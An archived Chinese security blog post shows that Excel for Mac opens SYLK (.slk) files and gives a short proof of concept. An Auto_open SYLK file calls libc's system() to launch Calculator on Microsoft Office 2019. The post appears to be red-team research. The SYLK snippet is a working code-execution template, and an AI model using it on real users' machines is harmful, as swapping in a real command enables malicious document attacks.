---
title: office_sylk_mac
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/office-sylk-mac.html
published_at: '2019-11-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- ATT&CK
- C2
- Mac
summary: 原因： POC 测试版本 Microsoft Office 2019 <https://objective-see.com/blog/blog0x50.html>
license: 版权归原作者所有
content_hash: sha256:208eed8c5c5c02791efa41f69aae114897b5f2c809472faa568bcf6459a10026
---

> **原文标题**：office_sylk_mac
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/office-sylk-mac.html>
> **发布日期**：2019-11-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20191109_093734.jpg)

原因：

```stylus
$ defaults read /Applications/Microsoft\ Excel.app/Contents/Info.plist
{
    BuildMachineOSBuild = 18G87;
    CFBundleDevelopmentRegion = en;
    CFBundleDisplayName = "Microsoft Excel";
    CFBundleDocumentTypes =     (
    {
        CFBundleTypeExtensions = (
            slk
        );
        CFBundleTypeIconFile = "XLS.icns";
        CFBundleTypeName = "Microsoft Excel SLK File (.slk)";
        CFBundleTypeOSTypes =             (
            SLKX
        );
    ...
```

POC

```stylus
ID;P
O;E
NN;NAuto_open;ER101C1;KOut Flank;F
C;X1;Y101;K0;ECALL("libc.dylib","system","JC","open -a Calculator")
C;X1;Y102;K0;EHALT()
E
```

测试版本 Microsoft Office 2019

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/icon.png)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/A5481E1758C738AF3576A9501E4D92AB.jpg)

<https://objective-see.com/blog/blog_0x50.html>
